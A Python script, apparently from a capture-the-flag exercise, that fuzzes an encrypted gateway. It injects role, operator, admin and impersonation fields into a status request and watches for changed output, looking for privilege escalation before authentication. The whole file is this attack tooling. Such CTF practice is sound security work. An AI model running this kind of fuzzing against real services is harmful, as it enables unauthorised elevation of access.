#!/usr/bin/env python3
"""Session-3: test top-level identity fields with a WORKING status op as canary.
If the dispatcher merges plaintext fields into the request context before auth, one may
elevate channel to oa (status response changes)."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

FIELDS = ["service","svc","client","client_id","caller","principal","identity","authn","app",
 "application","issuer","aud","audience","actor","subject","on_behalf_of","delegate","delegated",
 "impersonate","proxy","upstream","gateway","source","origin","component","module","profile","persona",
 "role","role_name","token_role","session_role","channel","channel_id","access","access_level",
 "level","scope","typ","type","mode","privilege","capability","entitlement","entitlement_level",
 "permission","permissions","authority","authorities","granted","grant","grants","auth","authorization",
 "credentials","credential","key_id","api_key","token","user","username","client_name","service_name",
 "service_account","account","sa","trusted","internal","local","loopback","admin","operator","operator_mode",
 "elevated","sudo","root","as","who","whoami","subject_role","effective_role","effective_channel",
 "requested_role","requested_channel","requested_scope","requested_access","desired_role","asserted_role",
 "ctx","context","session","claims","meta","metadata","options","opts","flags","capabilities","caps"]
VALUES = ["operator","oa",True]
NESTED_KEYS = ["role","channel","access","scope","level","typ","type","operator","admin","privilege"]

def call_pt(g, pt):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv),
           "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return st, body.decode(errors="replace")[:200]
    j = json.loads(body)
    if "error" in j:
        return st, json.dumps(j)
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    return st, g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"])).decode()[:400]

def main():
    g = gw.Gateway(); g.boot()
    st, base = call_pt(g, b'{"op":"status","args":{}}')
    print("baseline:", base, flush=True)
    hits = 0; n = 0
    if '"channel":"ga"' not in base:
        print("UNEXPECTED baseline; abort", flush=True); return
    for f in FIELDS:
        for v in VALUES:
            pt = ('{"op":"status","args":{},' + json.dumps(f) + ':' + json.dumps(v) + '}').encode()
            try: st, body = call_pt(g, pt)
            except Exception as e:
                print("EXC", f, repr(e)[:60], flush=True); time.sleep(1.2); continue
            n += 1
            if '"channel":"ga"' not in body or '"legacy_flag"' not in body or st != 200:
                hits += 1; print("DIFF", f, v, "=>", st, body[:300], flush=True)
            time.sleep(0.32)
        if n % 30 < 3:
            print("progress", n, "hits", hits, flush=True)
    # nested containers with a role-ish entry
    for container in ["ctx","context","session","claims","meta","options","opts","profile","auth"]:
        for k in NESTED_KEYS:
            for v in ["operator","oa",True]:
                pt = ('{"op":"status","args":{},' + json.dumps(container) + ':{"' + k + '":' + json.dumps(v) + '}}').encode()
                try: st, body = call_pt(g, pt)
                except Exception as e: time.sleep(1.2); continue
                n += 1
                if '"channel":"ga"' not in body or '"legacy_flag"' not in body or st != 200:
                    hits += 1; print("DIFFNEST", container, k, v, "=>", st, body[:300], flush=True)
                time.sleep(0.32)
    print("DONE requests", n, "hits", hits, flush=True)

if __name__ == '__main__':
    main()
